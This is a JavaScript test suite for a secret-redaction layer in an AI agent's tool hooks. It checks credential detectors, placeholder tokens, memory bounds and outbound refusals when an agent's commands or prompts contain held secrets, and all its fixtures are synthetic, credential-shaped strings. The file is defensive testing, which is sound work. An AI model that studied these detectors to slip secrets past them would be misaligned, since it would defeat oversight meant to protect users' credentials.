  // Reviewer at d1814348: `SERVICE_SECRET={"password":"alpha","client_secret":"..."}` was fully masked
  // at 28501c1f. Round 8 added the quoted key-value pattern; its replacement ran first, the whole-line
  // environment-dump value no longer occurred verbatim, and the rest of the line leaked.
  // Property: for every detector pattern that matches a text, every character it would mask ALONE is
  // masked by the full scrub. Checked over every pair of patterns and several overlapping layouts.
  const detector = await import('./detector.js');
  const { scrub } = await import('./scrub.js');
  const { testResetVaultWork, testVaultWork } = await import('./token-vault.js');
  const kinds = ['github-classic', 'github-fine-grained', 'aws-access-key', 'openai-api-key', 'slack-token', 'brave-api-key', 'jwt', 'private-key', 'assignment', 'op-output', 'key-value', 'environment-dump'];
  if (detector.PATTERN_KINDS) assert.deepEqual([...detector.PATTERN_KINDS], kinds, 'a detector pattern was added without joining this property');
  const W = 'word'; const S = '_SECRET'; const K = '_KEY';
  const sample = (kind, n) => ({
    'github-classic': `ghp_${`V34g${n}`.padEnd(36, 'q')}`,
    'github-fine-grained': `github_pat_${`V34f${n}`.padEnd(24, 'r')}`,
    'aws-access-key': `AKIA${`V34A${n}`.padEnd(16, 'Z')}`,
    'openai-api-key': `sk-${`V34o${n}`.padEnd(24, 's')}`,
    'slack-token': `xoxb-${`V34s${n}`.padEnd(12, 't')}`,
    'brave-api-key': `BSA${`V34b${n}`.padEnd(28, 'u')}`,
    jwt: `eyJ${`V34j${n}`}.eyJ${'v'.repeat(6)}.${'w'.repeat(6)}`,
    'private-key': `-----BEGIN RSA PRIV${'ATE'} KEY-----\nV34k${n}\n-----END RSA PRIV${'ATE'} KEY-----`,
    assignment: `pass${W}=v34assign${n}`,
    'op-output': `pass${W}: v34output${n} tail`,
    'key-value': `"pass${W}": "v34kv${n}"`,
    'environment-dump': `SERVICE${S}=v34env${n} more`,
  })[kind];
  const layouts = [
    (a, b) => `${a} ${b}`,
    (a, b) => `${a}${b}`,
    (a, b) => `SERVICE${S}={"pass${W}":"${a}","client_secret":"${b}"}`,
    (a, b) => `export API${K}=${a} ${b}`,
    (a, b) => `pass${W}: ${a} ${b}`,
    (a, b) => `tok${'en'}=${a}${b}`,
    (a, b) => `{"tok${'en'}": "${a} ${b}"}`,
    (a, b) => `${a}\n${b}`,
  ];
  const texts = [`SERVICE${S}={"pass${W}":"alpha","client_secret":"v34-short-13x"}`];
  let n = 0;
  for (const first of kinds) for (const second of kinds) for (const layout of layouts) texts.push(layout(sample(first, n += 1), sample(second, n += 1)));
  const occurrences = (text, value) => { const spans = []; for (let at = text.indexOf(value); value && at >= 0; at = text.indexOf(value, at + 1)) spans.push([at, at + value.length]); return spans; };
  const failures = [];
  testResetVaultWork();
  for (const text of texts) {
    const output = scrub(text, '', false).value;
    // Expand every issued token back to its value, recording which characters came from a token.
    const vault = testState();
    let expanded = ''; const masked = []; let last = 0;
    for (const match of output.matchAll(/secret:[a-z-]+#[a-f0-9]{6}/g)) {
      const entry = vault.get(match[0]);
      if (!entry) continue;
      const plain = output.slice(last, match.index);
      expanded += plain; masked.push(...Array(plain.length).fill(false));
      expanded += entry.value; masked.push(...Array(entry.value.length).fill(true));
      last = match.index + match[0].length;
    }
    const tail = output.slice(last); expanded += tail; masked.push(...Array(tail.length).fill(false));
    if (expanded !== text) { failures.push(`${JSON.stringify(text)}: the output does not expand back to the input: ${JSON.stringify(output)}`); continue; }
    for (const kind of kinds) {
      for (const { value } of detector.detections(text, '', [kind])) {
        for (const [from, to] of occurrences(text, value)) {
          const exposed = masked.slice(from, to).indexOf(false);
          if (exposed >= 0) { failures.push(`${JSON.stringify(text)}: ${kind} alone masks ${JSON.stringify(value)}, the full scrub leaves ${JSON.stringify(text.slice(from + exposed, to))}`); break; }
        }
      }
    }
  }
  assert(testVaultWork().prefixLookups > 0, 'V34 never exercised the real vault prefix path');
  assert.deepEqual(failures.slice(0, 5), [], `${failures.length} texts are masked less than by one of their patterns alone`);
});
await test('V29 the failure memory has an absolute bound: size, concurrency and expiry', async () => {
  // Measured by the reviewer at 28501c1f: 10,001 resident entries, 10,000 simultaneous distinct
  // resolvers, and expired entries kept until later activity. The per-reference bound held; the
  // ABSOLUTE one did not.
  const spawned = [];
  let release;
  const gate = new Promise((resolve) => { release = resolve; });
  const gated = { ...$, process: { run: async (argv) => { spawned.push(argv.at(-1)); await gate; return { exitCode: 1, stdout: '' }; } } };
  const burst = [];
  for (let at = 0; at < 10000; at += 1) burst.push(resolveReference(gated, `op://vault/burst-${at}/password`, ''));
  await new Promise((resolve) => setImmediate(resolve));
  const simultaneous = spawned.length;
  release();
  const results = await Promise.all(burst);
  assert(results.every((result) => result.token === null), 'a bounded-out request produced a token');
  assert(simultaneous <= 16, `10,000 distinct references ran ${simultaneous} resolvers at once`);
  const { referenceMemoryStats } = await import('./reference-runtime.js');
  const failing = { ...$, process: { run: async () => ({ exitCode: 1, stdout: '' }) } };
  for (let at = 0; at < 3000; at += 1) await resolveReference(failing, `op://vault/sequential-${at}/password`, '');
  const resident = referenceMemoryStats().failures;
  assert(resident <= 1024, `3,000 distinct failures left ${resident} resident entries`);
  // Expiry: once the window has passed, the NEXT access leaves nothing expired behind.
  const realNow = Date.now;
  try {
    Date.now = () => realNow() + 120_000;
    await resolveReference(failing, 'op://vault/after-expiry/password', '');
    assert(referenceMemoryStats().failures <= 1, `expired entries stayed resident: ${referenceMemoryStats().failures}`);
  } finally { Date.now = realNow; }
  // Leave nothing behind for the process: the entry just recorded carries the shifted clock.
  Date.now = () => realNow() + 240_000;
  try { await resolveReference(failing, 'op://vault/cleanup/password', ''); } finally { Date.now = realNow; }
});
await test('V36 the failure memory never exceeds its bound, in-flight resolutions included', async () => {
  // Reviewer at d1814348: with 1,023 failures remembered, 16 concurrent failures were all admitted -
  // each checked the size before any of them recorded - and the memory reached 1,039.
  const { referenceMemoryStats } = await import('./reference-runtime.js');
  const failing = { ...$, process: { run: async () => ({ exitCode: 1, stdout: '' }) } };
  for (let at = 0; referenceMemoryStats().failures < 1023 && at < 5000; at += 1) await resolveReference(failing, `op://vault/v36-fill-${at}/password`, '');
  assert.equal(referenceMemoryStats().failures, 1023, 'fixture precondition: 1,023 failures remembered');
  let release;
  const gate = new Promise((resolve) => { release = resolve; });
  const gated = { ...$, process: { run: async () => { await gate; return { exitCode: 1, stdout: '' }; } } };
  const burst = [];
  for (let at = 0; at < 16; at += 1) burst.push(resolveReference(gated, `op://vault/v36-burst-${at}/password`, ''));
  await new Promise((resolve) => setImmediate(resolve));
  const during = referenceMemoryStats();
  release();
  await Promise.all(burst);
  const after = referenceMemoryStats().failures;
  assert(during.failures + during.inFlight <= 1024, `remembered plus in flight reached ${during.failures + during.inFlight}`);
  assert(after <= 1024, `16 concurrent failures on a memory of 1,023 left ${after} entries`);
  // Leave nothing behind: the next access with the clock moved past the window expires everything.
  const realNow = Date.now;
  Date.now = () => realNow() + 480_000;
  try { await resolveReference(failing, 'op://vault/v36-cleanup/password', ''); } finally { Date.now = realNow; }
});
await test('V54 5,000 vault entries do not cause per-call vault scans', async () => {
  const { scrub } = await import('./scrub.js');
  const { testResetVaultWork, testVaultWork } = await import('./token-vault.js');
  const values = Array.from({ length: 5000 }, (_, index) => `v54-synthetic-value-${index.toString().padStart(4, '0')}`);
  for (const value of values) tokenize('assignment', value);
  testResetVaultWork();
  for (const value of values) tokenize('assignment', value);
  for (let callIndex = 0; callIndex < 1000; callIndex += 1) scrub(`ordinary output ${callIndex}`, '', false);
  const work = testVaultWork();
  assert(work.valueLookupSteps <= 5000, `5,000 existing-value lookups inspected ${work.valueLookupSteps} vault entries`);
  assert.equal(work.scrubEntryScans, 0, `1,000 scrub calls scanned ${work.scrubEntryScans} vault entries`);
  assert(work.prefixLookups <= 25_000, `1,000 short outputs caused ${work.prefixLookups} prefix lookups`);
});
await test('V59 empty values are never indexed and cannot hang scrubbing', async () => {
  const scrubUrl = new URL('./scrub.js', import.meta.url).href;
  const vaultUrl = new URL('./token-vault.js', import.meta.url).href;
  const source = `import { scrub } from ${JSON.stringify(scrubUrl)}; import { tokenize } from ${JSON.stringify(vaultUrl)}; scrub('warmup', '', false); tokenize('assignment', ''); scrub('ordinary', '', false);`;
  const child = spawnSync(process.execPath, ['--input-type=module', '-e', source], { timeout: 30_000, killSignal: 'SIGKILL', encoding: 'utf8' });
  assert.equal(child.error?.code, undefined, 'empty pending value made scrub exceed 30,000 ms');
  assert.equal(child.status, 0, 'empty pending value made scrub fail');
});
await test('V60 oversized values use bounded matching and never escape in an exception', async () => {
  const { scrub } = await import('./scrub.js');
  const { testResetVaultWork, testVaultWork } = await import('./token-vault.js');
  const value = `${'v60_'.repeat(10000)}end`;
  const before = testVaultWork();
  tokenize('assignment', value);
  const indexed = testVaultWork();
  assert.equal(indexed.prefixEntries, before.prefixEntries + 1, 'oversized value did not enter the prefix index');
  assert.equal(indexed.oversizedValues, before.oversizedValues + 1, 'oversized value did not enter the fallback index');
  for (let index = 0; index < 127; index += 1) tokenize('assignment', `v60_filler_${index}`);
  testResetVaultWork();
  let failure;
  try { scrub('ordinary unrelated output', '', false); } catch (error) { failure = error; }
  assert(!failure?.message.includes(value), 'matcher exception contained the oversized value');
  assert(!failure, 'oversized value made scrub throw');
  assert(testVaultWork().scrubEntryScans <= 32, `oversized fallback exceeded 32 candidate checks: ${testVaultWork().scrubEntryScans}`);
  assert.notEqual(scrub(value, '', false).value, value, 'oversized fallback did not scrub the value itself');
});
await test('V61 excluded values allocate no occurrences before eligibility filtering', async () => {
  const scrubUrl = new URL('./scrub.js', import.meta.url).href;
  const vaultUrl = new URL('./token-vault.js', import.meta.url).href;
  const source = `import { scrub } from ${JSON.stringify(scrubUrl)}; import { tokenize } from ${JSON.stringify(vaultUrl)}; tokenize('credential-uuid', 'a'); const text = 'a'.repeat(1000000); if (scrub(text, '', false).value !== text) process.exit(2);`;
  const child = spawnSync(process.execPath, ['--max-old-space-size=64', '--input-type=module', '-e', source], { timeout: 10_000, encoding: 'utf8' });
  assert.equal(child.error?.code, undefined, 'excluded one-character value exceeded 10,000 ms');
  assert.equal(child.status, 0, `excluded one-character value failed under a 64 MB heap (status ${child.status})`);
});
await test('V62 prefix matching stays within the old per-entry bound for shared prefixes', async () => {
  const { scrub } = await import('./scrub.js');
  const { testResetVaultWork, testVaultWork } = await import('./token-vault.js');
  const shared = 'a'.repeat(4086);
  for (let index = 0; index < 20; index += 1) tokenize('assignment', `${shared}b${index.toString().padStart(9, '0')}`);
  const text = 'a'.repeat(10_000);
  testResetVaultWork();
  assert.equal(scrub(text, '', false).value, text, 'non-matching shared-prefix values changed output');
  assert(testVaultWork().prefixCandidateChecks <= text.length * 20, `shared-prefix matcher tried ${testVaultWork().prefixCandidateChecks} candidates for ${text.length} text positions`);
  assert(testVaultWork().prefixCandidateSearches <= 20, `shared-prefix matcher made ${testVaultWork().prefixCandidateSearches} verification searches for 20 candidate values`);
});
await test('V68 long shared prefixes use one forward search per candidate value', async () => {
  const vaultUrl = new URL('./token-vault.js', import.meta.url).href;
  const source = `import { knownValueOccurrences, testResetVaultWork, testVaultWork, tokenize } from ${JSON.stringify(vaultUrl)}; const value = 'a'.repeat(32767) + 'b'; const text = 'a'.repeat(65536); tokenize('file', value); testResetVaultWork(); const matches = knownValueOccurrences(text); console.log(JSON.stringify({ matches: matches.length, work: testVaultWork() }));`;
  const child = spawnSync(process.execPath, ['--input-type=module', '-e', source], { timeout: 15_000, encoding: 'utf8' });
  assert.equal(child.error?.code, undefined, 'long shared-prefix reproduction exceeded 15,000 ms');
  assert.equal(child.status, 0, child.stderr.trim() || `long shared-prefix reproduction failed (status ${child.status})`);
  const { matches, work } = JSON.parse(child.stdout.trim());
  const regressions = [];
  if (matches !== 0) regressions.push(`non-matching candidate emitted ${matches} matches`);
  if (work.prefixCandidateChecks > 1) regressions.push(`one candidate caused ${work.prefixCandidateChecks} verification checks`);
  if (work.prefixCandidateSearches > 1) regressions.push(`one candidate caused ${work.prefixCandidateSearches} verification searches`);
  assert.deepEqual(regressions, [], `long shared-prefix verification regressions: ${regressions.join('; ')}`);
});
await test('V69 impossible-length candidates are rejected before prefix traversal', async () => {
  const vaultUrl = new URL('./token-vault.js', import.meta.url).href;
  const source = `import { knownValueOccurrences, testResetVaultWork, testVaultWork, tokenize } from ${JSON.stringify(vaultUrl)}; const text = 'a'.repeat(16000); for (let index = 0; index < 1000; index += 1) tokenize('assignment', text + 'b' + String(index)); testResetVaultWork(); const matches = knownValueOccurrences(text); const work = testVaultWork(); tokenize('file', 'aaaaaaaaZ'); testResetVaultWork(); const mixedMatches = knownValueOccurrences(text); console.log(JSON.stringify({ matches: matches.length, mixedMatches: mixedMatches.length, mixedWork: testVaultWork(), work }));`;
  const child = spawnSync(process.execPath, ['--input-type=module', '-e', source], { timeout: 5_000, encoding: 'utf8' });
  assert.equal(child.error?.code, undefined, 'impossible-length reproduction exceeded 5,000 ms');
  assert.equal(child.status, 0, child.stderr.trim() || `impossible-length reproduction failed (status ${child.status})`);
  const { matches, mixedMatches, mixedWork, work } = JSON.parse(child.stdout.trim());
  assert.equal(matches, 0, 'impossible-length candidates emitted matches');
  assert.equal(work.prefixCandidateChecks, 0, `${work.prefixCandidateChecks} impossible-length candidates reached verification`);
  assert.equal(work.prefixLookups, 0, `all-impossible buckets caused ${work.prefixLookups} prefix lookups`);
  assert.equal(mixedMatches, 0, 'mixed-length non-matching candidates emitted matches');
  assert(mixedWork.prefixLengthRejections >= 1000, `only ${mixedWork.prefixLengthRejections} impossible candidates were rejected before comparison`);
  assert.equal(mixedWork.prefixCandidateChecks, 1, `${mixedWork.prefixCandidateChecks} candidates reached verification after length filtering`);
});
await test('V63 excluded 4 KiB values complete under a 64 MB heap', async () => {
  const scrubUrl = new URL('./scrub.js', import.meta.url).href;
  const vaultUrl = new URL('./token-vault.js', import.meta.url).href;
  const source = `import { scrub } from ${JSON.stringify(scrubUrl)}; import { tokenize } from ${JSON.stringify(vaultUrl)}; for (let index = 0; index < 1000; index += 1) tokenize('credential-uuid', String(index).padStart(4, '0') + 'a'.repeat(4092)); if (scrub('x', '', false).value !== 'x') process.exit(2);`;
  const child = spawnSync(process.execPath, ['--max-old-space-size=64', '--input-type=module', '-e', source], { timeout: 20_000, encoding: 'utf8' });
  assert.equal(child.error?.code, undefined, '1,000 excluded 4 KiB values exceeded 20,000 ms under a 64 MB heap');
  assert.equal(child.status, 0, `1,000 excluded 4 KiB values failed under a 64 MB heap (status ${child.status})`);
});
await test('V64 duplicate values are filtered once before occurrence scanning', async () => {
  const vaultUrl = new URL('./token-vault.js', import.meta.url).href;
  const source = `import { knownValueOccurrences, testResetVaultWork, testVaultWork, tokenize } from ${JSON.stringify(vaultUrl)}; const value = 'a9Q7'; let latest; for (let index = 0; index < 2048; index += 1) { if (latest) tokenize('credential-uuid', latest); latest = tokenize('credential-uuid', value); } let eligibilityChecks = 0; const text = value.repeat(10000); testResetVaultWork(); const matches = knownValueOccurrences(text, (entry) => { eligibilityChecks += 1; return entry.token === latest; }, new Set()); console.log(JSON.stringify({ eligibilityChecks, matches: matches.length, work: testVaultWork() }));`;
  const child = spawnSync(process.execPath, ['--input-type=module', '-e', source], { timeout: 10_000, encoding: 'utf8' });
  assert.equal(child.error?.code, undefined, 'duplicate-value reproduction exceeded 10,000 ms');
  assert.equal(child.status, 0, child.stderr.trim() || `duplicate-value reproduction failed (status ${child.status})`);
  const { eligibilityChecks, matches, work } = JSON.parse(child.stdout.trim());
  assert(eligibilityChecks <= 4096, `2,048 duplicate values caused ${eligibilityChecks} eligibility checks`);
  assert.equal(work.shortValueScans, 1, 'duplicate values caused repeated occurrence scans');
  assert.equal(matches, 10000, 'eligible duplicate lost occurrences');
});
await test('V65 excluded absent prefixes do not scan a 16 million character output', async () => {
  const vaultUrl = new URL('./token-vault.js', import.meta.url).href;
  const source = `import { knownValueOccurrences, testResetVaultWork, testVaultWork, tokenize } from ${JSON.stringify(vaultUrl)}; for (let index = 0; index < 1024; index += 1) tokenize('credential-uuid', 'Z' + String(index).padStart(7, '0') + 'b'.repeat(4089)); const text = 'a'.repeat(16000000); testResetVaultWork(); if (knownValueOccurrences(text, () => false, new Set(['unconditional'])).length) process.exit(2); console.log(JSON.stringify(testVaultWork()));`;
  const child = spawnSync(process.execPath, ['--input-type=module', '-e', source], { timeout: 5_000, encoding: 'utf8' });
  assert.equal(child.error?.code, undefined, 'excluded absent-prefix reproduction exceeded 5,000 ms');
  assert.equal(child.status, 0, child.stderr.trim() || `excluded absent-prefix reproduction failed (status ${child.status})`);
  assert.equal(JSON.parse(child.stdout).prefixLookups, 0, 'excluded values caused prefix traversal');
});
await test('V66 the prefix index retains one entry reference and no per-character nodes', async () => {
  const { testRestoreVault, testVaultSnapshot, testVaultWork } = await import('./token-vault.js');
  const baseline = testVaultSnapshot();
  const before = testVaultWork();
  for (let index = 0; index < 1000; index += 1) tokenize('assignment', `v66_${index.toString().padStart(4, '0')}_${'x'.repeat(1000)}`);
  const after = testVaultWork();
  assert.equal(after.prefixEntries - before.prefixEntries, 1000, 'prefix index did not retain exactly one entry reference per added value');
  assert(after.prefixKeys - before.prefixKeys <= 1000, 'prefix index retained more than one map key per added value');
  assert(after.prefixKeyCharacters - before.prefixKeyCharacters <= 8_000, 'prefix index allocated more than eight key characters per added value');
  testRestoreVault(baseline);
});
await test('V67 value-map lookup agrees with the old vault scan', async () => {
  const { knownTokens, testRestoreVault, testVaultSnapshot } = await import('./token-vault.js');
  const baseline = testVaultSnapshot();
  const value = 'v67_lookup_value';
  tokenize('assignment', value);
  const heldValues = new Set([...knownTokens()].map(([, entry]) => entry.value));
  const oldToken = [...knownTokens()].find(([token, entry]) => entry.value === value && !heldValues.has(token))?.[0];
  assert(oldToken, 'old vault scan fixture found no reusable token');
  assert.equal(tokenize('assignment', value), oldToken, 'value-map lookup chose a different token than the old vault scan');
  testRestoreVault(baseline);
});
// An errored call's `result` is its error text. The host checks a hook's changed `result` against the tool's output
// schema, which a bare string fails ("expected object, received string"), so a scrubbed error must not go back as
// `{ result }`. The value is assembled at run time so this file never carries a detectable literal.
const erroredValue = ['xox', 'b-1234567890', '12-abcdefghij'].join('');
const erroredCore = (text, extra = {}) => ({ isError: true, result: text, text, ref: 7, ...extra });
await test('a scrubbed errored Bash result goes back as a refusal carrying the scrubbed error text', async () => {
  const answer = await bash($, { tool: 'Bash', command: 'sh -c "exit 1"' }, async () => erroredCore(`Exit code 1\ntok ${erroredValue}`, { context: ['rule text from below'] }));
  assert.equal(JSON.stringify(answer).includes(erroredValue), false, 'raw value reached the answer');
  assert.equal(answer.result, undefined, 'a string result would fail the host output-schema check');
  assert.equal(typeof answer.deny, 'string');
  assert.match(answer.deny, /Exit code 1/);
  assert.match(answer.deny, /secret:slack-token#/);
  assert.match(answer.deny, /rule text from below/, 'context from the hooks beneath was dropped');
});
await test('a scrubbed errored Grep result goes back as a refusal carrying the scrubbed error text', async () => {
  const answer = await hookForTool('Grep')($, { tool: 'Grep', pattern: 'x' }, async () => erroredCore(`grep failed near ${erroredValue}`));
  assert.equal(JSON.stringify(answer).includes(erroredValue), false, 'raw value reached the answer');
  assert.equal(answer.result, undefined, 'a string result would fail the host output-schema check');
  assert.match(answer.deny, /grep failed near secret:slack-token#/);
});
await test('an errored result with nothing to scrub is returned as core made it', async () => {
  const core = erroredCore('Exit code 1\nplain failure');
  const answer = await bash($, { tool: 'Bash', command: 'sh -c "exit 1"' }, async () => core);
  assert.equal(answer.deny, undefined);
  assert.equal(answer.result, core.result);
  assert.equal(answer.ref, core.ref);
});
await test('a scrubbed successful result keeps its typed record', async () => {
  const answer = await bash($, { tool: 'Bash', command: 'true' }, async () => ({ result: { stdout: `tok ${erroredValue}\n`, stderr: '', interrupted: false }, text: `tok ${erroredValue}\n`, ref: 8 }));
  assert.equal(answer.deny, undefined);
  assert.equal(typeof answer.result, 'object');
  assert.match(answer.result.stdout, /secret:slack-token#/);
});
// An outbound refusal must say WHAT matched, never the value, so the session can satisfy it in the same turn,
// and a held value too short to mean anything must not refuse an ordinary identifier that happens to contain it.
await test('a held value shorter than the coincidence floor does not refuse an id that contains it', async () => {
  const { testRestoreVault, testVaultSnapshot } = await import('./token-vault.js');
  const baseline = testVaultSnapshot();
  tokenize('op-json-concealed', '7342');
  const prompt = 'Review card 187673422687728310 and EXAMPLE-11328, then post to D0123ABCDEF.';
  let result;
  try { result = await hookForTool('Agent')($, { tool: 'Agent', prompt, agentId: 'fixture' }, async () => ({ text: 'spawned' })); } finally { testRestoreVault(baseline); }
  assert.equal(result?.deny, undefined, `refused on a short held value: ${result?.deny}`);
});
await test('a refusal on a held value names its token, field, position and length, never the value', async () => {
  const { testRestoreVault, testVaultSnapshot } = await import('./token-vault.js');
  const baseline = testVaultSnapshot();
  const held = 'fixture-held-9f3k2';
  const token = tokenize('onepassword', held);
  const prompt = `Use ${held} to log in.`;
  let result;
  try { result = await hookForTool('Agent')($, { tool: 'Agent', prompt, agentId: 'fixture' }, async () => ({ text: 'spawned' })); } finally { testRestoreVault(baseline); }
  assert.ok(result?.deny, 'a long held value was not refused');
  assert.equal(result.deny.includes(held), false, 'the refusal printed the value');
  assert.ok(result.deny.includes(`held value ${token}`), result.deny);
  assert.match(result.deny, /prompt at 4, 18 chars/);
  assert.ok(result.deny.includes(`replace it with ${token}`), 'no same-turn remedy');
});
await test('a refusal on the base64 of a held value says so', async () => {
  const { testRestoreVault, testVaultSnapshot } = await import('./token-vault.js');
  const baseline = testVaultSnapshot();
  const held = 'fixture-held-base64-77';
  const token = tokenize('onepassword', held);
  const encoded = Buffer.from(held).toString('base64');
  let result;
  try { result = await hookForTool('Agent')($, { tool: 'Agent', prompt: `blob ${encoded}`, agentId: 'fixture' }, async () => ({ text: 'spawned' })); } finally { testRestoreVault(baseline); }
  assert.ok(result?.deny, 'the base64 form was not refused');
  assert.equal(result.deny.includes(encoded), false, 'the refusal printed the encoded value');
  assert.ok(result.deny.includes(`base64 of held value ${token}`), result.deny);
  assert.match(result.deny, new RegExp(`prompt at 5, ${encoded.length} chars`));
});
await test('a refusal on a detector pattern names the detector, position and length, never the value', async () => {
  // A value no earlier lock has put in the vault: a held one is rightly named as held instead.
  const raw = ['xox', 'p-5551234567', '89-qrstuvwxyz'].join('');
  const prompt = `token is ${raw} ok`;
  const result = await hookForTool('Agent')($, { tool: 'Agent', prompt, agentId: 'fixture' }, async () => ({ text: 'spawned' }));
  assert.ok(result?.deny, 'the pattern was not refused');
  assert.equal(result.deny.includes(raw), false, 'the refusal printed the value');
  assert.match(result.deny, new RegExp(`slack-token detector: prompt at 9, ${raw.length} chars`));
  assert.match(result.deny, /Remove the raw value/);
});
// Over-wide capture case: a detection is the secret VALUE itself - never a span that crosses a
// line break or carries the key, the indentation, or the surrounding YAML/JSON syntax. A held value
// that spans "token:\n    type" later refused every outbound text containing that structure.
await test('no detection crosses a line break or carries its key syntax', () => {
  const structural = {
    'yaml key with a nested child': 'auth:\n  token:\n    type: reference\n',
    'yaml key after a blank line': 'name: x\n\n  token: abc123fixture\n',
    'yaml key whose value is a nested map': 'metadata:\n  credential:\n    type: reference\n    name: work\n',
    'assignment with the value on the next line': 'token=\nnextline\n',
    'quoted key with the value on the next line': '{"token":\n  "abcfixture"}',
    'environment dump with the value on the next line': 'export API_TOKEN=\n  value\n',
    'concealed object with no value field': '{\n  "type": "CONCEALED",\n  "label": "password"\n}\n',
  };
  for (const [name, text] of Object.entries(structural)) {
    for (const detection of detections(text)) {
      assert.equal(/[\r\n]/.test(detection.value), false, `${name}: ${detection.kind} captured across a line break`);
      assert.equal(/(?:^|["'\s])(?:token|secret|password|credential|type|export)["']?\s*[:=]/i.test(detection.value), false, `${name}: ${detection.kind} captured key syntax`);
    }
  }
  const values = (text) => detections(text).map(({ kind, value }) => `${kind}=${value}`);
  assert.deepEqual(values('password: hunter2-fixture\n'), ['op-output=hunter2-fixture']);
  assert.deepEqual(values('  token: abc123fixture  \n'), ['op-output=abc123fixture']);
  assert.deepEqual(values('token=abc123fixture\n'), ['assignment=abc123fixture']);
  assert.deepEqual(values('{"password": "hunter2-fixture"}'), ['key-value=hunter2-fixture']);
  assert.deepEqual(values('export API_TOKEN=abc123fixture\n'), ['environment-dump=abc123fixture']);
  assert.deepEqual(values('{"type":"CONCEALED","value":IMPRECISEFAKEKEY0123456789}'), ['op-json-concealed=IMPRECISEFAKEKEY0123456789']);
});
await test('a bounded capture still hides the value and keeps the line readable', async () => {
  const { testRestoreVault, testVaultSnapshot } = await import('./token-vault.js');
  const baseline = testVaultSnapshot();
  testRestoreVault({ ...baseline, tokens: [], values: [], tokenByValue: [], pending: [] });
  try {
    const result = await call('op item get example', 'password: hunter2-capture-fixture\nuser: someone\n');
    assert.equal(result.text.includes('hunter2-capture-fixture'), false, 'the value reached the tool result');
    assert.match(result.text, /^password: secret:op-output#[a-f0-9]{6}\nuser: someone\n/);
  } finally { testRestoreVault(baseline); }
});
// Review round on 7819ebed^..578fd20e (critic-xhigh and Astra). Each lock runs on an
// emptied vault so an earlier lock's held values cannot decide it.
const freshVault = async (body) => {
  const { testRestoreVault, testVaultSnapshot } = await import('./token-vault.js');
  const baseline = testVaultSnapshot();
  testRestoreVault({ ...baseline, tokens: [], values: [], tokenByValue: [], pending: [], refusedRegistrations: new Map() });
  try { return await body(); } finally { testRestoreVault(baseline); }
};
const agentCall = (prompt) => hookForTool('Agent')($, { tool: 'Agent', prompt, agentId: 'fixture' }, async () => ({ text: 'spawned' }));
const assertNotHeld = async (value) => {
  const { knownValueOccurrences, testVaultSnapshot } = await import('./token-vault.js');
  const snapshot = testVaultSnapshot();
  assert.equal(snapshot.values.has(value), false, 'refused value entered held values');
  assert.equal(knownValueOccurrences(value).some(({ token }) => snapshot.tokens.get(token)?.value === value), false, 'refused value entered the matching index');
  assert.equal(snapshot.pending.some((entry) => entry.value === value), false, 'refused value entered pending publication');
};
await test('F1 whitespace registrations leave multiline Bash input unchanged', () => freshVault(async () => {
  for (const value of ['\n', '  ', '\r\n']) {
    assert.match(tokenize('op-output', value), /^secret:op-output#/, 'whitespace masking did not issue an ephemeral token');
    await assertNotHeld(value);
  }
  const command = 'echo one\necho two';
  let forwarded;
  const answer = await bash($, { tool: 'Bash', command }, async (event) => { forwarded = event.command; return { text: 'one\ntwo' }; });
  assert.equal(answer.deny, undefined, 'whitespace registration refused multiline Bash');
  assert.equal(forwarded, command);
  assert.equal(answer.text, 'one\ntwo');
}));
await test('F2 trimmed one to three character values are never held or masked', () => freshVault(async () => {
  for (const value of ['Q', 'Q7', 'Q7z', '  Q7z\r\n', '😀😀']) {
    assert.match(tokenize('file', value), /^secret:file#/, 'short masking did not issue an ephemeral token');
    await assertNotHeld(value);
  }
  const text = 'Q Q7 Q7z  Q7z\r\n😀😀';
  assert.equal((await hookForTool('Grep')($, { tool: 'Grep', pattern: 'x' }, async () => ({ text }))).text, text);
  const boundary = 'Q7z9';
  assert.match(tokenize('file', boundary), /^secret:file#/);
}));
await test('F3 trimmed case insensitive common words are never held or masked', () => freshVault(async () => {
  for (const value of ['report', 'Report', ' \tREPORT\r\n', 'was', 'now', 'true', 'false', 'null', 'none', 'undefined']) {
    assert.match(tokenize('op-output', value), /^secret:op-output#/, 'common-word masking did not issue an ephemeral token');
    await assertNotHeld(value);
  }
  const text = 'Report what was happening now in the report';
  assert.equal((await call('echo ordinary', text)).text, text);
  assert.equal((await agentCall(text)).deny, undefined);
}));
await test('F4 distinctive secrets retain inbound result stream and outbound protection', () => freshVault(async () => {
  const value = 'FAKE-q7X9m2R8v4Z6';
  const token = tokenize('file', value);
  assert.match(token, /^secret:file#/);
  assert.equal(testState().get(token)?.value, value);
  assert.match((await call('echo ordinary', `value ${value}`)).text, /secret:file#/);
  const input = { text: `password: ${value}` };
  let received;
  await receive($, input, async (event) => { received = event; });
  assert.equal(received.text.includes(value), false);
  const chunks = [];
  const next = () => (async function* () { yield { kind: 'text', index: 0, text: value }; return { text: value }; })();
  const iterator = turnStep($, {}, next);
  let final;
  for (;;) { const step = await iterator.next(); if (step.done) { final = step.value; break; } chunks.push(step.value); }
  assert.equal(JSON.stringify([chunks, final]).includes(value), false, 'distinctive secret reached the assistant stream');
  let executed = false;
  const answer = await bash($, { tool: 'Bash', command: `echo ${value}` }, async () => { executed = true; });
  assert.ok(answer.deny, 'distinctive secret was not refused outbound');
  assert.equal(executed, false);
}));
function registrationEvents() {
  return [...journalSnapshot().values()].flatMap((text) => text.trim().split('\n').filter(Boolean).map((line) => JSON.parse(line))).filter((event) => event.action === 'registration-refused');
}
await test('F5 refused registration journals kind and count without values or hashes', () => freshVault(async () => {
  const before = logs.length;
  const beforeEvents = registrationEvents().length;
  const beforeCalls = calls.length;
  for (const value of ['\n', '\r\n', 'Q7', 'report']) tokenize('op-output', value);
  await prompt($, { text: 'ordinary prose' }, async (event) => event);
  const refused = registrationEvents().slice(beforeEvents);
  assert.deepEqual(refused.map(({ kinds, count }) => ({ kinds, count })), [
    { kinds: ['op-output'], count: 2 }, { kinds: ['op-output'], count: 1 }, { kinds: ['op-output'], count: 1 },
  ]);
  assert.equal(logs.length, before);
  assert.equal(/report|Q7|#[a-f0-9]{6}|sha256/.test(JSON.stringify(refused)), false, 'refusal journal disclosed value material');
  const published = calls.slice(beforeCalls).filter((call) => call.key === 'detections').at(-1)?.value;
  assert.equal(published?.entries?.some((entry) => entry.kind === 'op-output') ?? false, false);
}));
await test('F6 under floor op reads refuse execution with a reason and register nothing', () => freshVault(async () => {
  for (const [index, value, reason] of [[0, '\n\n', 'whitespace'], [1, 'Q7', 'short'], [2, 'Report\r\n', 'common-word'], [3, '\r\n', 'whitespace'], [4, '', 'whitespace']]) {
    const before = registrationEvents().length;
    let reads = 0;
